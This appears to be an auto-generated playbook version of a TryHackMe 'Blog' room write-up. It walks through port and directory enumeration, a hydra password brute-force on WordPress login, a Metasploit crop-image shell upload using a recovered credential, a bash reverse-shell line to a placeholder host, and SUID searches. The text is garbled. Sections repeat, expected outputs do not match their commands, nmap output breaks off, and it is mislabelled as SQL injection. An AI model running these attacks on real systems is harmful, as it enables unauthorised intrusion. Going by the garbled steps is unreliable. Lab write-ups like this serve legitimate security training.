# Blog

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A3DB3F62E24994FD`
> Repository: xnomas/TryHackMe-Writeups
> Original path: blog/README.md
> Source: https://github.com/xnomas/TryHackMe-Writeups/blob/32b0e52657a746cd5ceeb229f0b1c4faa27e68b1/blog/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

I start every box with nmap. Usually with the syntax nmap -sC -sV -vv -oN nmap.txt IP. I think it's good practice to also run a scan on all ports like so: nmap -sC -sV -vv -oN nmap.txt -p- IP Output: Open ports*:

## Concept

I start every box with nmap. Usually with the syntax nmap -sC -sV -vv -oN nmap.txt IP. I think it's good practice to also run a scan on all ports like so: nmap -sC -sV -vv -oN nmap.txt -p- IP Output: Open ports*:

## Objective

Reproduce the documented solution for Blog and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Nmap
- Website
- Gobuster
- Gobuster (command 2)

## Tools

nmap, gobuster, netcat, python, file, hydra, ltrace

## Phases

### analysis: Nmap

I start every box with nmap. Usually with the syntax nmap -sC -sV -vv -oN nmap.txt IP. I think it's good practice to also run a scan on all ports like so: nmap -sC -sV -vv -oN nmap.txt -p- IP Output: Open ports*:

```bash
445
80
22
139
```

**Expected:** PORT    STATE SERVICE     REASON         VERSION
22/tcp  open  ssh         syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 57:8a:da:90:ba:ed:3a:47:0c:05:a3:f7:a8:0a:8d:78 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC3hfvTN6e0P9PLtkjW4dy+6vpFSh1PwKRZrML7ArPzhx1yVxBP7kxeIt3lX/qJWpxyhlsQwoLx8KDYdpOZlX5Br1PskO6H66P+AwPMYwooSq24qC/Gxg4NX9MsH/lzoKnrgLDUaAqGS5ugLw6biXITEVbxrjBNdvrT1uFR9sq+Yuc1JbkF8dxMF51tiQF35g0Nqo+UhjmJJg73S/VI9oQtYzd2GnQC8uQxE8Vf4lZpo6ZkvTDQ7om3t/cvsnNCgwX28/TRcJ53unRPmos13iwIcuvtfKlrP5qIY75YvU4U9nmy3+tjqfB1e5CESMxKjKesH0IJTRhEjAyxjQ1HUINP
|   256 c2:64:ef:ab:b1:9a:1c:87:58:7c:4b:d5:0f:20:46:26 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBJtovk1nbfTPnc/1GUqCcdh8XLsFpDxKYJd96BdYGPjEEdZGPKXv5uHnseNe1SzvLZBoYz7KNpPVQ8uShudDnOI=
|   256 5a:f2:62:92:11:8e:ad:8a:9b:23:82:2d:ad:53:bc:16 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAICfVpt7khg8YIghnTYjU1VgqdsCRVz7f1Mi4o4Z45df8
80/tcp  ope

### analysis: Website

Going to the website, we see a pretty standard blog with a special note from the authors mom: I noticed two things, the name Billy... well obiously, this is Billy Joel's blog. So that might give us a username, next the mothers signoff iloveyou written in this format is a password from the infamous wordlist rockyou.txt. Lets run some more enum, I start with my tool webctf, it looks for comments, script sources, image sources and alts and server response headers.

Documented artifact:
Hey Billy!  I think this is such a good idea.  With your recent firing, you can use this blog to write tutorials and guides, helping people that are just getting started in the IT industry like you were.  I’m sure it’ll help a lot of people.  

Remember not to let it get you down!  Stay positive, keep doing what you’re doing and something good will come your way.

Oh and don’t forget to hide this post once you get up and running…that would be embarrassing lol!

iloveyou,
Mom

**Expected:** webctf http://{target_ip}/

=============
COMMENTS
=============

[+] 1 :   .search-toggle 
[+] 2 :   .site-description 
[+] 3 :   .header-titles 
[+] 4 :   .nav-toggle 
[+] 5 :   .header-titles-wrapper 
[+] 6 :   .primary-menu-wrapper 
[+] 7 :   .search-toggle 
[+] 8 :   .header-toggles 
[+] 9 :   .header-navigation-wrapper 
.
.
.
. 
[+] 54 :   #site-footer 

=============
SCRIPTS
=============

[+] 1 : http://blog.thm/wp-content/themes/twentytwenty/assets/js/index.js?ver=1.3
[+] 2 : http://blog.thm/wp-includes/js/wp-embed.min.js?ver=5.0

=============
IMAGES
=============

sources:
--------

alts:
-----

===================
INTERESTING HEADERS
===================

Server : Apache/2.4.29 (Ubuntu)

### analysis: Gobuster

gobuster dir -u http://IP/ -w common.txt -t 15 after being finished with common.txt I run directory-list-2.3-medium.txt. Both are available in the /usr/share/wordlists/ directory on Kali. common.txt results*:

```bash
/.hta (Status: 403)
/.htaccess (Status: 403)
/.htpasswd (Status: 403)
/0 (Status: 301)
/admin (Status: 302)
/atom (Status: 301)
/dashboard (Status: 302)
/embed (Status: 301)
/favicon.ico (Status: 200)
/feed (Status: 301)
/index.php (Status: 301)
/login (Status: 302)
/page1 (Status: 301)
/rdf (Status: 301)
/robots.txt (Status: 200)
/rss2 (Status: 301)
/rss (Status: 301)
/server-status (Status: 403)
/wp-admin (Status: 301)
/wp-content (Status: 301)
/wp-includes (Status: 301)
```

### analysis: Gobuster (command 2)

gobuster dir -u http://IP/ -w common.txt -t 15 after being finished with common.txt I run directory-list-2.3-medium.txt. Both are available in the /usr/share/wordlists/ directory on Kali. common.txt results*:

```bash
/rss (Status: 301)
/login (Status: 302)
/0 (Status: 301)
/feed (Status: 301)
/atom (Status: 301)
/wp-content (Status: 301)
/admin (Status: 302)
/rss2 (Status: 301)
/wp-includes (Status: 301)
/rdf (Status: 301)
/page1 (Status: 301)
/' (Status: 301)
/dashboard (Status: 302)
/%20 (Status: 301)
.
.
.
```

### recon: Wordpress scanning

Okay, so here's the deal. I don't like the new model of wpscan, so I avoid having to create an account to get an API key etc. I tried running the "alternative" vane, ofcourse it is quite old and barely works. But after some really hard work, I got two usernames: Please just use wpscan and dont be as stubborn as I am. Also, wpscan is not needed, clicking on the post authors name under their post is just fine! Their username is then included in the url like so: http://blog.thm/author/kwheel/ time

**Expected:** bjoel
kwheel

### analysis: Hydra

Using

```bash
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt {target_ip} http-post-form "/wp-login.php:log=^USER^&pwd=<REDACTED_SECRET>"
```

### analysis: Finding vulnerabilities

vane wasnt that bad afterall, atleast it told us the wordpress version! Using the wappalyzer browser extension works just fine. Run searchsploit Wordpress 5.0 and we get this output:

Documented artifact:
--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                                                                                                   |  Path
--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
WordPress Core 5.0 - Remote Code Execution                                                                                                                                       | php/webapps/46511.js
WordPress Core 5.0.0 - Crop-image Shell Upload (Metasploit)                                                                                                                      | php/remote/46662.rb      <--------- notice this
WordPress Core < 5.2.3 - Viewing Unauthenticated/Password/Private Posts

### analysis: Metasploit

The crop-image exploit is on metasploit, we can find it using msfconsole: the whole process looks like this: Time to look for flags :)

Documented artifact:
msf5 > search crop-image

Matching Modules
================

   #  Name                            Disclosure Date  Rank       Check  Description
   -  ----                            ---------------  ----       -----  -----------
   0  exploit/multi/http/wp_crop_rce  2019-02-19       excellent  Yes    WordPress Crop-image Shell Upload

**Expected:** msf5 exploit(multi/http/wp_crop_rce) > set PASSWORD ******
PASSWORD => ******
msf5 exploit(multi/http/wp_crop_rce) > set RHOSTS IP
RHOSTS => {target_ip}
msf5 exploit(multi/http/wp_crop_rce) > set VHOST blog.thm
VHOST => blog.thm
msf5 exploit(multi/http/wp_crop_rce) > set USERNAME kwheel
USERNAME => kwheel
msf5 exploit(multi/http/wp_crop_rce) > exploit

[*] Started reverse TCP handler on {target_ip}:4444 
[*] Authenticating with WordPress using kwheel:cutiepie1...
[+] Authenticated with WordPress
[*] Preparing payload...
[*] Uploading payload
[+] Image uploaded
[*] Including into theme
[*] Sending stage (38247 bytes) to {target_ip}
[*] Meterpreter session 1 opened ({target_ip}:4444 -> {target_ip}:43512) at 2021-01-21 14:14:54 -0500
[*] Attempting to clean up files...

meterpreter > getuid
Server username: www-data (33)

### analysis: Metasploit (command 2)

The crop-image exploit is on metasploit, we can find it using msfconsole: the whole process looks like this: Time to look for flags :)

```bash
bash -i >& /dev/tcp/YOUR_IP/8888 0>&1
```

**Expected:** msf5 exploit(multi/http/wp_crop_rce) > set PASSWORD ******
PASSWORD => ******
msf5 exploit(multi/http/wp_crop_rce) > set RHOSTS IP
RHOSTS => {target_ip}
msf5 exploit(multi/http/wp_crop_rce) > set VHOST blog.thm
VHOST => blog.thm
msf5 exploit(multi/http/wp_crop_rce) > set USERNAME kwheel
USERNAME => kwheel
msf5 exploit(multi/http/wp_crop_rce) > exploit

[*] Started reverse TCP handler on {target_ip}:4444 
[*] Authenticating with WordPress using kwheel:cutiepie1...
[+] Authenticated with WordPress
[*] Preparing payload...
[*] Uploading payload
[+] Image uploaded
[*] Including into theme
[*] Sending stage (38247 bytes) to {target_ip}
[*] Meterpreter session 1 opened ({target_ip}:4444 -> {target_ip}:43512) at 2021-01-21 14:14:54 -0500
[*] Attempting to clean up files...

meterpreter > getuid
Server username: www-data (33)

### analysis: USER

Searching around a bit, I found /home/bjoel and a file called user.txt:

```bash
www-data@blog:/home/bjoel$ cat user.txt
You won't find what you're looking for here.

TRY HARDER
```

### privilege_escalation: PRIVESC

My next thought was about privesc, so I ran two find commands: Next up, ltrace:

```bash
find / -type f -user bjoel -perm /4000 2>/dev/null
```

**Expected:** Not an Admin.

### privilege_escalation: PRIVESC (command 2)

My next thought was about privesc, so I ran two find commands: Next up, ltrace:

```bash
find / -type f -user root -perm /4000 2>/dev/null
```

**Expected:** Not an Admin.

## Source

- Repository: `xnomas/TryHackMe-Writeups`
- Path: `blog/README.md`
- Commit: `32b0e52657a746cd5ceeb229f0b1c4faa27e68b1`
- URL: https://github.com/xnomas/TryHackMe-Writeups/blob/32b0e52657a746cd5ceeb229f0b1c4faa27e68b1/blog/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
